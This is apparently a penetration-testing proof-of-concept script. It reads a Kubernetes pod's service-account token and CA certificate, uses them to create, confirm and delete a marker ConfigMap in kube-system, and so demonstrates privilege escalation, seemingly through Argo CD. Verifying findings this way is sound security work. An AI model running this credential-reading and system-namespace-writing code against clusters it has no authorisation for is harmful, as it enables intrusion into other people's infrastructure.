import ssl, http.client, json, base64
tok=open('/var/run/secrets/kubernetes.io/serviceaccount/token').read().strip()
ctx=ssl.create_default_context(cafile='/var/run/secrets/kubernetes.io/serviceaccount/ca.crt')
def req(method, path, body=None):
    c=http.client.HTTPSConnection('kubernetes.default.svc', 443, context=ctx, timeout=25)
    h={'Authorization':'Bearer '+tok}
    if body is not None:
        h['Content-Type']='application/json'; body=json.dumps(body)
    c.request(method, path, headers=h, body=body)
    r=c.getresponse(); b=r.read().decode('utf-8','replace'); c.close()
    return r.status, b
cm={'apiVersion':'v1','kind':'ConfigMap','metadata':{'name':'pentest-write-poc','namespace':'kube-system'},'data':{'marker':'argocd-admin-escalation-poc'}}
st,b=req('POST','/api/v1/namespaces/kube-system/configmaps',cm)
print('CREATE configmap kube-system =>', st, b[:200])
st,b=req('GET','/api/v1/namespaces/kube-system/configmaps/pentest-write-poc')
print('GET confirm =>', st, ('present marker='+('argocd-admin-escalation-poc' in b)) if st==200 else b[:200])
st,b=req('DELETE','/api/v1/namespaces/kube-system/configmaps/pentest-write-poc')
print('DELETE =>', st, b[:200])
st,b=req('GET','/api/v1/namespaces/kube-system/configmaps/pentest-write-poc')
print('GET after delete =>', st, b[:200])
